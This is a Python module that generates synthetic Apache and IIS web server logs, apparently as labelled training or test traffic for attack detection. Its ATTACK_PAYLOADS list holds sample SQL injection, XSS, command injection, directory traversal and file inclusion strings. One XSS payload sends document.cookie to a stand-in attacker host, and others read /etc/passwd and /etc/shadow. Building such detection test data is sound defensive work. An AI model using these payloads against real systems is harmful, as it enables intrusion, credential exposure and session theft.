"""Synthetic web traffic generation and background simulation engine."""

import random
import threading
import time
from datetime import datetime


class LogGenerator:
    """Generates Apache Combined and IIS W3C logs, including simulated attacks."""

    USER_AGENTS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)", "Mozilla/5.0 (X11; Linux x86_64)", "curl/7.68.0", "python-requests/2.31.0"]
    NORMAL_ENDPOINTS = [("GET", "/index.html", 200, 1420), ("GET", "/products/catalog", 200, 4820), ("POST", "/login.php", 302, 512), ("GET", "/static/css/style.css", 200, 2304), ("GET", "/static/js/main.js", 200, 12040), ("GET", "/about-us", 200, 3100), ("GET", "/contact", 200, 1890), ("POST", "/api/v1/telemetry", 204, 0)]
    ATTACK_PAYLOADS = [
        ("GET", "/login.php?user=admin' OR '1'='1&pass=123", "SQL Injection", "Initial Access", 200),
        ("POST", "/api/search?q=1 UNION SELECT username, password FROM users--", "SQL Injection", "Initial Access", 200),
        ("GET", "/item.php?id=-1' UNION ALL SELECT NULL,NULL,VERSION()--", "SQL Injection", "Initial Access", 500),
        ("GET", "/search?q=<script>alert('XSS')</script>", "Cross-Site Scripting", "Execution", 200),
        ("POST", "/comments?msg=<img src=x onerror=fetch('http://attacker.com/cookie?c='+document.cookie)>", "Cross-Site Scripting", "Execution", 200),
        ("POST", "/tools/ping?host=127.0.0.1%3Bwhoami", "Command Injection", "Execution", 200),
        ("GET", "/cgi-bin/status?cmd=cat%20/etc/passwd", "Command Injection", "Execution", 500),
        ("GET", "/download.php?file=../../../../etc/passwd", "Directory Traversal", "Discovery", 403),
        ("GET", "/view?page=..\\..\\..\\windows\\win.ini", "Directory Traversal", "Discovery", 200),
        ("GET", "/static/..%2f..%2f..%2fetc%2fshadow", "Directory Traversal", "Discovery", 403),
        ("GET", "/index.php?page=http://malicious.site/shell.txt", "File Inclusion", "Discovery", 500),
        ("POST", "/admin/sudo_escalate?user=www-data&priv=root", "Privilege Escalation", "Privilege Escalation", 401),
    ]

    @staticmethod
    def generate_ip():
        return f"{random.randint(1, 254)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"

    @classmethod
    def generate_entry(cls, server_type, is_vulnerable):
        ip, user_agent, timestamp = cls.generate_ip(), random.choice(cls.USER_AGENTS), datetime.now()
        if is_vulnerable:
            method, uri, attack_type, stage, status_code = random.choice(cls.ATTACK_PAYLOADS)
            bytes_sent = random.randint(300, 1500)
        else:
            method, uri, status_code, bytes_sent = random.choice(cls.NORMAL_ENDPOINTS)
            attack_type, stage = None, None
        if server_type == "Apache":
            time_str = timestamp.strftime("%d/%b/%Y:%H:%M:%S +0000")
            log = f'{ip} - - [{time_str}] "{method} {uri} HTTP/1.1" {status_code} {bytes_sent} "-" "{user_agent}"'
        else:
            log = f'{timestamp:%Y-%m-%d} {timestamp:%H:%M:%S} 192.168.1.100 {method} {uri} {ip} {user_agent.replace(" ", "+")} {status_code} {bytes_sent}'
        return {"log": log, "is_vulnerable": is_vulnerable, "attack_type": attack_type, "stage": stage, "server": server_type}


class SimulationEngine:
    """Runs traffic generation in a background thread and writes events to a queue."""

    def __init__(self, log_queue):
        self.log_queue, self.running, self.thread = log_queue, False, None

    def start(self, server_type, eps, duration, vulnerable_pct):
        if self.running:
            return
        self.running = True
        self.thread = threading.Thread(target=self._run, args=(server_type, eps, duration, vulnerable_pct), daemon=True)
        self.thread.start()

    def stop(self):
        self.running = False

    def _run(self, server_type, eps, duration, vulnerable_pct):
        start_time, vulnerable_ratio = time.time(), vulnerable_pct / 100
        while self.running:
            if time.time() - start_time >= duration:
                self.log_queue.put({"type": "COMPLETED"})
                self.running = False
                break
            loop_start = time.time()
            for _ in range(eps):
                if not self.running:
                    break
                entry = LogGenerator.generate_entry(server_type, random.random() < vulnerable_ratio)
                entry["type"] = "LOG"
                self.log_queue.put(entry)
            time.sleep(max(0.0, 1.0 - (time.time() - loop_start)))
